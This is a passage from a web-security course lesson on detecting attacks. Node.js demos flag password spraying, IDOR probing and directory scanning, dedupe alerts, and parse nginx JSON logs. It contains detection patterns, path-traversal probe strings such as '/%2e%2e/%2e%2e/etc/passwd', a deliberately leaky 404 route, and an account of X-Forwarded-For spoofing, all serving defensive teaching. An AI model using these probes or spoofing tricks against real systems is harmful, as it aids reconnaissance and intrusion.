  console.log('&#92;n=== PHASE 4: Distributed 401 wave (6 botnet IPs, 1 attempt each) ===');
  for (let i = 1; i &lt;= 6; i++) {
    await fetch(&#96;&#36;{base}/api/login&#96;, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-trusted-client-ip': &#96;192.0.2.&#36;{i}&#96; },
      body: JSON.stringify({ email: 'an@fpt.demo', password: &#96;Guess#&#36;{i}&#96; }),
    });
  }

  console.log('&#92;n=== DETECTED SECURITY ALERTS ===');
  for (const alert of alerts) {
    console.log(JSON.stringify(alert));
  }
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runSimulation();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== PHASE 1: Normal user traffic (1 typo + valid reads) ===
Alerts after normal traffic: 0

=== PHASE 2: Password spraying (1 IP tries 1 password across 5 accounts) ===
  Spray an@fpt.demo -&gt; HTTP 401
  Spray binh@fpt.demo -&gt; HTTP 401
  Spray chi@fpt.demo -&gt; HTTP 401
  Spray dung@fpt.demo -&gt; HTTP 401
  Spray em@fpt.demo -&gt; HTTP 401

=== PHASE 3: IDOR probing (logged-in u-101 probes 4 others orders) ===
  Probe /api/orders/1002 as u-101 -&gt; HTTP 403
  Probe /api/orders/1003 as u-101 -&gt; HTTP 403
  Probe /api/orders/1004 as u-101 -&gt; HTTP 403
  Probe /api/orders/1005 as u-101 -&gt; HTTP 403

=== PHASE 4: Distributed 401 wave (6 botnet IPs, 1 attempt each) ===

=== DETECTED SECURITY ALERTS ===
{"severity":"HIGH","rule":"PASSWORD_SPRAYING","ip":"198.51.100.77","distinctAccounts":5,"total401":5,"sampleRequestId":"req-0008"}
{"severity":"HIGH","rule":"IDOR_OR_AUTHZ_PROBING","userId":"u-101","distinctDeniedPaths":4,"total403":4,"sampleRequestId":"req-0012"}
{"severity":"HIGH","rule":"GLOBAL_401_SPIKE","total401InWindow":12,"sampleRequestId":"req-0018"}</div>

<p>Look closely at what happened across all four phases. Phase 1 produced a normal password typo and valid reads — <strong>0 alerts</strong>, no false alarm. Phase 2 tried only <em>one</em> wrong password per account, so a traditional "lock account after 5 failures" rule would not have noticed anything, yet counting distinct failed emails per IP immediately caught <code>PASSWORD_SPRAYING</code>. Phase 3 caught <code>u-101</code> probing four foreign order IDs as <code>IDOR_OR_AUTHZ_PROBING</code>. And Phase 4 spread failures across six separate botnet IPs (1 attempt each), which slipped past per-IP rules but tripped <code>GLOBAL_401_SPIKE</code>. Notice why <code>global401Timestamps.length === 12</code> uses <code>===</code> instead of <code>&gt;=</code>: using <code>===</code> is a quick, crude deduplication trick so the alert fires only once right as the threshold is crossed; in production, use <code>&gt;=</code> paired with a cooldown window as shown in Demo 3. Every single alert includes a <code>sampleRequestId</code> so you can jump straight to the exact log line.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — reading <code>req.socket.remoteAddress</code> behind nginx, or assuming <code>X-Real-IP</code> alone protects Express <code>trust proxy</code>.</strong> On a typical VPS running Docker behind <a href="/courses/nginx">nginx</a>, <code>req.socket.remoteAddress</code> inside Express is <em>always</em> <code>127.0.0.1</code> or the Docker bridge IP (such as <code>172.18.0.x</code>). If your detector groups by that IP, all legitimate users share one bucket — so normal typos trigger false alerts or block everyone at once. Going to the opposite extreme and blindly reading the first IP in <code>X-Forwarded-For</code> is just as broken: an attacker simply sends <code>X-Forwarded-For: 1.1.1.1</code>, <code>2.2.2.2</code>, <code>3.3.3.3</code> on every request and stays below every per-IP threshold forever! Worse, a very common half-fix is setting only <code>proxy_set_header X-Real-IP &#36;remote_addr;</code> in nginx and turning on <code>app.set('trust proxy', 1)</code> in Express: <strong>Express's <code>req.ip</code> reads <code>X-Forwarded-For</code>, NOT <code>X-Real-IP</code>!</strong> Because nginx did not overwrite <code>X-Forwarded-For</code>, the client's spoofed header passes straight through nginx and still fools <code>req.ip</code>. <strong>Fix:</strong> block direct public access to Express's internal port, and choose one consistent strategy: (a) in nginx overwrite <code>proxy_set_header X-Forwarded-For &#36;remote_addr;</code> (or use <code>proxy_set_header X-Forwarded-For &#36;proxy_add_x_forwarded_for;</code> paired with <code>app.set('trust proxy', 1)</code> matching the exact number of trusted proxy hops — never <code>trust proxy: true</code>), <em>or</em> (b) leave <code>trust proxy</code> off and read <code>req.headers['x-real-ip']</code> explicitly set by <code>proxy_set_header X-Real-IP &#36;remote_addr;</code>.</p></div>

<h3>4. Path scanning (directory enumeration) and canary routes</h3>
<p>Before exploiting a web application, attackers run reconnaissance — automated tools like <code>ffuf</code>, <code>gobuster</code>, <code>feroxbuster</code>, or <code>nuclei</code> fire wordlists of hundreds or thousands of candidate paths against your domain. Think of it like <strong>a burglar walking down an apartment hallway testing every doorknob and peeking under every doormat</strong> hoping someone left a spare key in plain sight.</p>
<p>On a real VPS running Node.js or Spring Boot, path scanners look for three favourite targets:</p>
<ul>
<li><strong>Accidentally exposed secrets &amp; repos:</strong> <code>/.env</code>, <code>/.env.production</code>, <code>/.git/config</code>, <code>/docker-compose.yml</code>, <code>/backup.sql</code>, <code>/database.zip</code> (recall <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Lesson 7.1</a>).</li>
<li><strong>Forgotten admin, CMS, or debug panels:</strong> <code>/wp-login.php</code>, <code>/phpmyadmin</code>, <code>/actuator/env</code>, <code>/actuator/heapdump</code>, <code>/debug/vars</code>, <code>/server-status</code>.</li>
<li><strong>Path traversal &amp; injection probes:</strong> <code>/../../etc/passwd</code>, <code>/%2e%2e/%2e%2e/etc/passwd</code> (recall <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Lesson 1.3</a>). <em>Important nuance:</em> <code>new URL(req.url).pathname</code> in Node.js (and <code>&#36;uri</code> in nginx) normalises <code>../</code> and <code>%2e%2e</code> away before your rule sees it — so traversal patterns must always be checked against the raw <code>req.url</code> (and single-decoded <code>req.url</code>), and in nginx logs you must record <code>&#36;request_uri</code> to keep the original un-normalised string.</li>
</ul>

<p><strong>Why counting raw <code>404</code>s alone fails:</strong> A real user visiting an outdated link from Google or a page with one missing image naturally produces a few <code>404</code>s. To separate real users from scanners, combine <strong>two sharper signals</strong>:</p>
<ol>
<li><strong>Canary / sensitive-path probes (zero-legitimate-traffic paths):</strong> No real user or browser ever legitimately requests <code>/.git/config</code>, <code>/.env</code>, or <code>/actuator/heapdump</code> on your Node.js app. Even <em>one</em> hit on a canary pattern is a reliable automated-scanner signal — log an isolated first hit at <code>LOW</code> severity (daily digest only), and escalate to <code>MEDIUM</code> if the same IP keeps hitting canary paths or <code>HIGH</code> when it triggers a full directory sweep.</li>
<li><strong>Distinct <code>404</code> path burst:</strong> A user refreshing a broken page hits the <em>same</em> URL 3 times (<code>distinctPaths = 1</code>). A directory scanner hits dozens of <em>different</em> non-existent paths in seconds (<code>distinctPaths &gt;= 8</code> or <code>15</code> within 60 seconds).</li>
</ol>
<p>Equally important is <strong>what your <code>404</code> response reveals back</strong>. If an unhandled file lookup prints <code>ENOENT: no such file or directory, open '/srv/labflow-api/public/.env'</code>, your error message just handed the scanner your exact server directory layout! Always return a uniform, minimal <code>{"error":"Not Found","requestId":"..."}</code> to the client while recording full details privately in server logs. Run Demo 2 on <code>127.0.0.1:18593</code> to verify the leaky vs hardened <code>404</code> response, raw <code>req.url</code> traversal detection, and severity escalation from <code>LOW</code> &rarr; <code>MEDIUM</code> &rarr; <code>HIGH</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/02-detect-path-scanning.mjs</span>
<span class="tok-comment">// Local demo on 127.0.0.1:18593 — detect sensitive canary probes, raw path traversal,</span>
<span class="tok-comment">// and directory scans, and compare a leaky 404 handler vs a hardened uniform 404 handler.</span>
import http from 'node:http';

const PORT = 18593;
const WINDOW_MS = 60_000;

<span class="tok-comment">// High-signal normalized paths no normal browser ever requests on a Node.js web app</span>
const CANARY_PATTERNS = [
  /^&#92;/&#92;.env(&#92;..+)?&#36;/i,
  /^&#92;/&#92;.git(&#92;/|&#36;)/i,
  /^&#92;/wp-(login|admin|config)/i,
  /^&#92;/phpmyadmin/i,
  /^&#92;/actuator&#92;/(env|heapdump)/i,
];

<span class="tok-comment">// Tested against raw req.url (and single-decoded req.url) because new URL(req.url).pathname</span>
<span class="tok-comment">// normalizes ../ and %2e%2e away before your handler ever sees it!</span>
const TRAVERSAL_PATTERN = /(^|&#92;/)&#92;.&#92;.(&#92;/|&#92;&#92;|&#36;)/;

const notFoundByIp = new Map(); <span class="tok-comment">// ip -&gt; [{ ts, path }]</span>
const canaryHitsByIp = new Map(); <span class="tok-comment">// ip -&gt; [ts]</span>
const detections = [];

function decodeOnce(raw) {
  try {
    return decodeURIComponent(raw);
  } catch {
    return raw;
  }
}

function inspectNotFound(ip, pathname, rawUrl, requestId) {
  const now = Date.now();
  const isTraversal = TRAVERSAL_PATTERN.test(rawUrl) || TRAVERSAL_PATTERN.test(decodeOnce(rawUrl));
  const isCanary = CANARY_PATTERNS.some((re) =&gt; re.test(pathname)) || isTraversal;

  if (isCanary) {
    if (!canaryHitsByIp.has(ip)) canaryHitsByIp.set(ip, []);
    const hits = canaryHitsByIp.get(ip);
    hits.push(now);
    while (hits.length &gt; 0 &amp;&amp; now - hits[0] &gt; WINDOW_MS) hits.shift();

    <span class="tok-comment">// First isolated probe -&gt; LOW (daily digest); repeated canary hits from same IP -&gt; MEDIUM</span>
    const severity = hits.length &gt;= 2 ? 'MEDIUM' : 'LOW';
    detections.push({
      severity,
      rule: 'SENSITIVE_PATH_CANARY_PROBE',
      ip,
      path: isTraversal ? rawUrl : pathname,
      canaryHitsInWindow: hits.length,
      requestId,
    });
  }

  if (!notFoundByIp.has(ip)) notFoundByIp.set(ip, []);
  const list = notFoundByIp.get(ip);
  list.push({ ts: now, path: isTraversal ? rawUrl : pathname });
  while (list.length &gt; 0 &amp;&amp; now - list[0].ts &gt; WINDOW_MS) list.shift();

  const distinctPaths = new Set(list.map((e) =&gt; e.path));
  <span class="tok-comment">// Using === fires once right when the threshold is crossed (crude dedup);</span>
  <span class="tok-comment">// in production, use &gt;= with a cooldown window like Demo 3.</span>
  if (distinctPaths.size === 8) {
    detections.push({
      severity: 'HIGH',
      rule: 'DIRECTORY_ENUMERATION_BURST',
      ip,
      distinct404Paths: distinctPaths.size,
      requestId,
    });
  }
}

let reqSeq = 0;

const server = http.createServer((req, res) =&gt; {
  const requestId = 'scan-' + String(++reqSeq).padStart(4, '0');
  <span class="tok-comment">// LAB SIMULATION ONLY: never trust client-sent IP headers in production; read from a trusted proxy.</span>
  const clientIp = req.headers['x-trusted-client-ip'] || req.socket.remoteAddress;
  const rawUrl = req.url || '/';
  const pathname = new URL(rawUrl, 'http://127.0.0.1').pathname;

  if (pathname === '/api/health') {
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ status: 'ok' }));
  }

  <span class="tok-comment">// Vulnerable comparison route: leaks internal filesystem path on missing file</span>
  if (pathname.startsWith('/leaky-static/')) {
    const file = pathname.slice('/leaky-static/'.length);
    res.writeHead(404, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({
      error: &#96;ENOENT: no such file or directory, open '/srv/labflow-api/public/&#36;{file}'&#96;,
    }));
  }

  <span class="tok-comment">// Hardened fallback: uniform 404 response externally, full context logged internally</span>
  inspectNotFound(clientIp, pathname, rawUrl, requestId);
  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'Not Found', requestId }));
});

<span class="tok-comment">// Send a raw request path without client-side URL normalization (like curl --path-as-is)</span>
function rawGet(rawPath, ip) {
  return new Promise((resolve, reject) =&gt; {
    http.get(
      { hostname: '127.0.0.1', port: PORT, path: rawPath, headers: { 'x-trusted-client-ip': ip } },
      (res) =&gt; {
        res.resume();
        res.on('end', () =&gt; resolve(res.statusCode));
      },
    ).on('error', reject);
  });
}

async function runDemo() {
  const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

  console.log('=== 1. Leaky vs Hardened 404 response ===');
  const leaky = await fetch(&#96;&#36;{base}/leaky-static/.env&#96;, {
    headers: { 'x-trusted-client-ip': '198.51.100.20' },
  });
  console.log('Leaky 404 body   :', await leaky.text());

  const safe = await fetch(&#96;&#36;{base}/.env&#96;, {
    headers: { 'x-trusted-client-ip': '198.51.100.20' },
  });
  console.log('Hardened 404 body:', await safe.text());

  console.log('&#92;n=== 2. Normal user hits 1 valid route + 2 broken links ===');
  await fetch(&#96;&#36;{base}/api/health&#96;, { headers: { 'x-trusted-client-ip': '203.0.113.5' } });
  await fetch(&#96;&#36;{base}/favicon.ico&#96;, { headers: { 'x-trusted-client-ip': '203.0.113.5' } });
  await fetch(&#96;&#36;{base}/old-article-2024&#96;, { headers: { 'x-trusted-client-ip': '203.0.113.5' } });
  console.log('Detections triggered by normal user (203.0.113.5):',
    detections.filter((d) =&gt; d.ip === '203.0.113.5').length);

  console.log('&#92;n=== 3. Automated scanner probes sensitive files, traversal &amp; enumerates paths ===');
  const scannerPaths = [
    '/.git/config',
    '/wp-login.php',
    '/%2e%2e/%2e%2e/etc/passwd',
    '/admin',
    '/backup.sql',
    '/api/internal',
    '/debug',
    '/metrics',
    '/config.json',
  ];
  for (const p of scannerPaths) {
    await rawGet(p, '198.51.100.99');
  }

  console.log('&#92;n=== DETECTED SCANNER EVENTS ===');
  for (const d of detections) {
    console.log(JSON.stringify(d));
  }
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runDemo();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== 1. Leaky vs Hardened 404 response ===
Leaky 404 body   : {"error":"ENOENT: no such file or directory, open '/srv/labflow-api/public/.env'"}
Hardened 404 body: {"error":"Not Found","requestId":"scan-0002"}

=== 2. Normal user hits 1 valid route + 2 broken links ===
Detections triggered by normal user (203.0.113.5): 0

=== 3. Automated scanner probes sensitive files, traversal &amp; enumerates paths ===

=== DETECTED SCANNER EVENTS ===
{"severity":"LOW","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.20","path":"/.env","canaryHitsInWindow":1,"requestId":"scan-0002"}
{"severity":"LOW","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.99","path":"/.git/config","canaryHitsInWindow":1,"requestId":"scan-0006"}
{"severity":"MEDIUM","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.99","path":"/wp-login.php","canaryHitsInWindow":2,"requestId":"scan-0007"}
{"severity":"MEDIUM","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.99","path":"/%2e%2e/%2e%2e/etc/passwd","canaryHitsInWindow":3,"requestId":"scan-0008"}
{"severity":"HIGH","rule":"DIRECTORY_ENUMERATION_BURST","ip":"198.51.100.99","distinct404Paths":8,"requestId":"scan-0013"}</div>

<p>Notice how clean and consistent the signal is: the normal student hitting <code>/favicon.ico</code> and an old link triggered <strong>0 detections</strong>; the isolated single hit on <code>/.env</code> from <code>198.51.100.20</code> was logged at <code>LOW</code> severity (digest only); meanwhile <code>198.51.100.99</code> escalated from <code>LOW</code> (<code>/.git/config</code>) to <code>MEDIUM</code> on repeated probes (including <code>/%2e%2e/%2e%2e/etc/passwd</code> caught on raw + single-decoded <code>req.url</code>), and finally tripped <code>HIGH DIRECTORY_ENUMERATION_BURST</code> at 8 distinct 404 paths (using <code>=== 8</code> as crude one-shot dedup; in production, use <code>&gt;=</code> with a cooldown window as in Demo 3) — all without ever leaking <code>/srv/labflow-api/public/</code>.</p>

<h3>5. Designing actionable alerts — and defeating alert fatigue</h3>
<p>Detection rules are useless if they spam your Telegram or Slack channel 500 times a day. Remember the Target 2013 lesson: once engineers start muting the alert channel, you are effectively blind again. Good alerting for a solo developer or a small backend team rests on <strong>three rules</strong>:</p>
<ol>
<li><strong>Route by severity (3 tiers):</strong> Do not send background internet bot noise to the same channel that wakes you up at 3 AM.</li>
<li><strong>Deduplicate with a cooldown window:</strong> If one IP sends 1,000 failed logins in two minutes, send <em>one</em> alert with a count — not 1,000 notifications — and stay quiet for that same <code>(ruleId, actor)</code> key for 5–15 minutes unless severity escalates.</li>
<li><strong>Correlate failure + success:</strong> Twenty failed logins (<code>401</code>) from an IP means someone is <em>knocking</em> (<code>MEDIUM</code>). Twenty failed logins immediately followed by <strong>one <code>200 OK</code> login</strong> for that account from the same IP means <strong>they may have just broken in</strong> (<code>CRITICAL</code> — wake up now!).</li>
</ol>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Tier 1 — LOW (Daily Digest / Dashboard Only)</div><div class="lz-nsub">Single automated bot hitting <code>/.env</code> or <code>/wp-login.php</code> and receiving <code>404</code>. Never ping a phone; aggregate into a daily summary metric.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Tier 2 — MEDIUM / HIGH (Team Security Channel + Cooldown)</div><div class="lz-nsub">Sustained active probing against <em>real</em> endpoints: password spraying on <code>/api/login</code>, IDOR <code>403</code> burst by a logged-in user, <code>401 SESSION_REVOKED</code> replay, or directory enumeration burst. Send once per cooldown window with sample <code>requestId</code>s.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Tier 3 — CRITICAL (Immediate Page / Urgent Alert)</div><div class="lz-nsub">High-confidence signs of compromise: brute-force <code>401</code> burst followed by <code>200 OK</code>, unexpected admin privilege grant, or mass data-export spike. Bypass cooldown and link directly to the incident runbook (<a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Lesson 9.3</a>).</div></div></div>
</div>

<p>Every alert sent to humans should carry <strong>five mandatory fields</strong> so the responder does not waste ten minutes guessing: (1) <code>severity</code> + <code>ruleId</code>, (2) concise <code>summary</code> with counts, (3) <code>actor</code> (trusted IP and/or <code>userId</code>), (4) sample <code>requestIds</code> to grep logs instantly, and (5) <code>nextAction</code> telling you what to check first. Demo 3 runs this exact deduplication, routing, and correlation engine offline:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/03-alert-engine-dedup-and-triage.mjs</span>
<span class="tok-comment">// Offline demo: deduplication with cooldown, severity routing,</span>
<span class="tok-comment">// and stateful correlation (401 burst followed by 200 OK -&gt; CRITICAL takeover alert).</span>

const COOLDOWN_MS = 300_000; <span class="tok-comment">// 5 minutes</span>
const dedupState = new Map(); <span class="tok-comment">// dedupKey -&gt; { lastSentAt, suppressedCount }</span>
const dispatched = [];

function routeChannel(severity) {
  if (severity === 'CRITICAL') return 'urgent_page_oncall';
  if (severity === 'HIGH' || severity === 'MEDIUM') return 'slack_security_alerts';
  return 'daily_digest_log';
}

function emitAlert({ nowMs, severity, ruleId, key, summary, actor, requestIds, nextAction }) {
  const dedupKey = &#96;&#36;{ruleId}:&#36;{key}&#96;;
  const prev = dedupState.get(dedupKey);

  <span class="tok-comment">// Suppress duplicate alerts within cooldown window (unless CRITICAL escalation)</span>
  if (prev &amp;&amp; severity !== 'CRITICAL' &amp;&amp; nowMs - prev.lastSentAt &lt; COOLDOWN_MS) {
    prev.suppressedCount += 1;
    return { sent: false, suppressedCount: prev.suppressedCount };
  }

  const suppressedBefore = prev ? prev.suppressedCount : 0;
  dedupState.set(dedupKey, { lastSentAt: nowMs, suppressedCount: 0 });

  const payload = {
    channel: routeChannel(severity),
    severity,
    ruleId,
    summary,
    actor,
    requestIds,
    suppressedDuplicates: suppressedBefore,
    nextAction,
  };
  dispatched.push(payload);
  return { sent: true, payload };
}

<span class="tok-comment">// Track recent 401 failures per (ip, account) to correlate with a sudden 200 OK</span>
const recentFailures = new Map(); <span class="tok-comment">// &#96;&#36;{ip}|&#36;{account}&#96; -&gt; { count, requestIds }</span>

function processAuthEvent(ev) {
  const pair = &#96;&#36;{ev.ip}|&#36;{ev.account}&#96;;
  if (ev.status === 401) {
    const entry = recentFailures.get(pair) || { count: 0, requestIds: [] };
    entry.count += 1;
    if (entry.requestIds.length &lt; 3) entry.requestIds.push(ev.requestId);
    recentFailures.set(pair, entry);

    if (entry.count &gt;= 5) {
      emitAlert({
        nowMs: ev.ts,
        severity: 'MEDIUM',
        ruleId: 'BRUTE_FORCE_ATTEMPT',
        key: pair,
        summary: &#96;&#36;{entry.count} failed logins for &#36;{ev.account} from &#36;{ev.ip}&#96;,
        actor: { ip: ev.ip, account: ev.account },
        requestIds: [...entry.requestIds],
        nextAction: 'Verify rate-limit hit; check if IP targets other accounts (Runbook 9.3).',
      });
    }
    return;
  }

  if (ev.status === 200) {
    const prior = recentFailures.get(pair);
    if (prior &amp;&amp; prior.count &gt;= 5) {
      emitAlert({
        nowMs: ev.ts,
        severity: 'CRITICAL',
        ruleId: 'POSSIBLE_ACCOUNT_TAKEOVER',
        key: pair,
        summary: &#96;Login SUCCEEDED for &#36;{ev.account} from &#36;{ev.ip} right after &#36;{prior.count} failures&#96;,
        actor: { ip: ev.ip, account: ev.account },
        requestIds: [...prior.requestIds, ev.requestId],
        nextAction: 'Revoke sessions immediately (logout-all), notify owner, inspect post-login audit log.',
      });
      recentFailures.delete(pair);
    }
  }
}

<span class="tok-comment">// 1. Background scanner noise -&gt; LOW -&gt; daily digest only</span>
emitAlert({
  nowMs: 1_000,
  severity: 'LOW',
  ruleId: 'SINGLE_BOT_ENV_PROBE',
  key: '198.51.100.88',
  summary: '1 request to /.env returned 404',
  actor: { ip: '198.51.100.88' },
  requestIds: ['req-0001'],
  nextAction: 'No immediate page; review in daily scanner digest.',
});

<span class="tok-comment">// 2. Simulate 20 rapid failed logins from attacker IP against admin@labflow.demo</span>
const start = 10_000;
for (let i = 1; i &lt;= 20; i++) {
  processAuthEvent({
    ts: start + i * 500,
    ip: '198.51.100.42',
    account: 'admin@labflow.demo',
    status: 401,
    requestId: 'req-' + String(100 + i),
  });
}

<span class="tok-comment">// 3. On attempt 21, attacker guesses password and gets HTTP 200 OK!</span>
processAuthEvent({
  ts: start + 25_000,
  ip: '198.51.100.42',
  account: 'admin@labflow.demo',
  status: 200,
  requestId: 'req-121',
});

console.log('Total raw trigger events processed: 22');
console.log('Total alerts actually dispatched  :', dispatched.length);
console.log('Duplicates suppressed for BRUTE_FORCE_ATTEMPT:',
  dedupState.get('BRUTE_FORCE_ATTEMPT:198.51.100.42|admin@labflow.demo').suppressedCount);
console.log('&#92;n=== DISPATCHED ALERTS ===');
for (const item of dispatched) {
  console.log(JSON.stringify(item));
}</code></pre>
<div class="out">Total raw trigger events processed: 22
Total alerts actually dispatched  : 3
Duplicates suppressed for BRUTE_FORCE_ATTEMPT: 15

=== DISPATCHED ALERTS ===
{"channel":"daily_digest_log","severity":"LOW","ruleId":"SINGLE_BOT_ENV_PROBE","summary":"1 request to /.env returned 404","actor":{"ip":"198.51.100.88"},"requestIds":["req-0001"],"suppressedDuplicates":0,"nextAction":"No immediate page; review in daily scanner digest."}
{"channel":"slack_security_alerts","severity":"MEDIUM","ruleId":"BRUTE_FORCE_ATTEMPT","summary":"5 failed logins for admin@labflow.demo from 198.51.100.42","actor":{"ip":"198.51.100.42","account":"admin@labflow.demo"},"requestIds":["req-101","req-102","req-103"],"suppressedDuplicates":0,"nextAction":"Verify rate-limit hit; check if IP targets other accounts (Runbook 9.3)."}
{"channel":"urgent_page_oncall","severity":"CRITICAL","ruleId":"POSSIBLE_ACCOUNT_TAKEOVER","summary":"Login SUCCEEDED for admin@labflow.demo from 198.51.100.42 right after 20 failures","actor":{"ip":"198.51.100.42","account":"admin@labflow.demo"},"requestIds":["req-101","req-102","req-103","req-121"],"suppressedDuplicates":0,"nextAction":"Revoke sessions immediately (logout-all), notify owner, inspect post-login audit log."}</div>

<p>Instead of 22 noisy messages, the engine sent <strong>3 crisp, properly routed alerts</strong>: 1 quiet digest entry, 1 team-channel brute-force notice (suppressing 15 duplicate triggers during cooldown), and 1 urgent <code>CRITICAL</code> page the instant the attacker succeeded after 20 failures.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — dumping raw HTTP headers or request bodies into Slack/Telegram alerts.</strong> When building a quick webhook alert to Telegram or Discord on a VPS, developers sometimes serialize <code>req.headers</code> or <code>req.body</code> straight into the chat message "to debug faster". That turns your chat history into a leak of <code>Authorization: Bearer ...</code> tokens, session cookies, and attempted user passwords (violating everything from <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Lesson 9.1</a>). Chat alerts must contain <em>metadata only</em>: rule ID, trusted IP, route pattern, counts, and <code>requestId</code>s.</p></div>

<h4>Putting it on a real VPS: analysing JSON nginx logs &amp; catching spoofed headers</h4>
<p>On a production VPS running <code>nginx</code> in front of Next.js and Express, your first layer of visibility is the <strong>nginx access log</strong>. By switching nginx to structured JSON logs (using <code>escape=json</code>) and logging <code>&#36;remote_addr</code> (the real TCP peer IP), <code>&#36;http_x_forwarded_for</code> (what the client sent), and <code>&#36;request_uri</code> (which preserves the raw un-normalised path including <code>../</code> or <code>%2e%2e</code>, unlike normalised <code>&#36;uri</code>), you can detect attacks <em>and</em> catch attackers trying to spoof their IP — even for paths nginx rejected before Express ever saw them. The snippet below shows how nginx is configured in production (illustrative configuration, not executed directly; Demo 4 immediately below parses this exact JSON log format offline):</p>

<pre><code class="language-nginx"><span class="tok-comment"># /etc/nginx/conf.d/security-log.conf (illustrative VPS config, not executed here)</span>
log_format json_security escape=json
  '{"ts":"&#36;time_iso8601",'
  '"remote_addr":"&#36;remote_addr",'
  '"xff":"&#36;http_x_forwarded_for",'
  '"method":"&#36;request_method",'
  '"uri":"&#36;uri",'
  '"raw_uri":"&#36;request_uri",'
  '"status":&#36;status,'
  '"req_id":"&#36;request_id"}';

access_log /var/log/nginx/security_access.json json_security;

<span class="tok-comment"># If VPS sits behind Cloudflare/CDN, uncomment &amp; keep official CDN ranges updated:</span>
<span class="tok-comment"># set_real_ip_from 173.245.48.0/20;  # ...all published Cloudflare IPv4/IPv6 ranges</span>
<span class="tok-comment"># real_ip_header CF-Connecting-IP;</span>

<span class="tok-comment"># Overwrite X-Forwarded-For with &#36;remote_addr so Express app.set('trust proxy', 1)</span>
<span class="tok-comment"># cannot be fooled by a client-forged X-Forwarded-For header (Express does NOT read X-Real-IP!).</span>
<span class="tok-comment"># (Alternatively, use &#36;proxy_add_x_forwarded_for with trust proxy = 1, or disable trust proxy</span>
<span class="tok-comment"># and read req.headers['x-real-ip'] while blocking direct public access to port 4000.)</span>
location /api/ {
  proxy_set_header X-Real-IP &#36;remote_addr;
  proxy_set_header X-Forwarded-For &#36;remote_addr;
  proxy_set_header X-Request-Id &#36;request_id;
  proxy_pass http://127.0.0.1:4000;
}</code></pre>

<div class="callout warn"><strong>Deploying behind Cloudflare or another CDN (very common in SWP391 &amp; OJT):</strong> If Cloudflare proxies traffic to your VPS, the TCP peer <code>&#36;remote_addr</code> reaching nginx is Cloudflare's edge IP — so grouping directly by <code>remote_addr</code> lumps every visitor into one bucket! Enable nginx's <code>ngx_http_realip_module</code> (<code>set_real_ip_from &lt;CDN CIDR ranges&gt;;</code> and <code>real_ip_header CF-Connecting-IP;</code>), and restrict firewall access on ports 80/443 to those CDN ranges. Nginx will then trust <code>CF-Connecting-IP</code> <em>only</em> from genuine CDN IPs and automatically replace <code>&#36;remote_addr</code> with the real client IP for both access logs and upstream headers.</div>

<p>Now run Demo 4 to triage a realistic batch of JSON nginx logs — spotting a <code>401</code> brute-force IP trying to spoof <code>X-Forwarded-For</code> with 5 fake IPs, a path scanner hitting sensitive canary files, and an authenticated user triggering repeated <code>403</code>s:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/04-nginx-log-analyzer.mjs</span>
<span class="tok-comment">// Offline log-triage script for JSON-formatted nginx access logs on a VPS.</span>
<span class="tok-comment">// Detects: (1) 401/403 spikes, (2) path-scanning bots, (3) spoofed X-Forwarded-For headers.</span>

const SAMPLE_NGINX_JSON_LOGS = [
  <span class="tok-comment">// Normal student traffic</span>
  '{"ts":"2026-12-01T02:00:01Z","remote_addr":"203.0.113.15","xff":"-","method":"GET","uri":"/courses/web-security","status":200,"req_id":"nx-01"}',
  '{"ts":"2026-12-01T02:00:02Z","remote_addr":"203.0.113.15","xff":"-","method":"POST","uri":"/api/login","status":200,"req_id":"nx-02"}',
  <span class="tok-comment">// Attacker A: tries spoofing X-Forwarded-For with fake IPs while hitting /api/login</span>
  '{"ts":"2026-12-01T02:01:01Z","remote_addr":"198.51.100.50","xff":"1.1.1.1","method":"POST","uri":"/api/login","status":401,"req_id":"nx-03"}',
  '{"ts":"2026-12-01T02:01:02Z","remote_addr":"198.51.100.50","xff":"2.2.2.2","method":"POST","uri":"/api/login","status":401,"req_id":"nx-04"}',
  '{"ts":"2026-12-01T02:01:03Z","remote_addr":"198.51.100.50","xff":"3.3.3.3","method":"POST","uri":"/api/login","status":401,"req_id":"nx-05"}',
  '{"ts":"2026-12-01T02:01:04Z","remote_addr":"198.51.100.50","xff":"4.4.4.4","method":"POST","uri":"/api/login","status":401,"req_id":"nx-06"}',
  '{"ts":"2026-12-01T02:01:05Z","remote_addr":"198.51.100.50","xff":"5.5.5.5","method":"POST","uri":"/api/login","status":401,"req_id":"nx-07"}',
  <span class="tok-comment">// Attacker B: internet path scanner probing sensitive files</span>
  '{"ts":"2026-12-01T02:02:01Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/.env","status":404,"req_id":"nx-08"}',
  '{"ts":"2026-12-01T02:02:01Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/.git/config","status":404,"req_id":"nx-09"}',
  '{"ts":"2026-12-01T02:02:02Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/wp-login.php","status":404,"req_id":"nx-10"}',
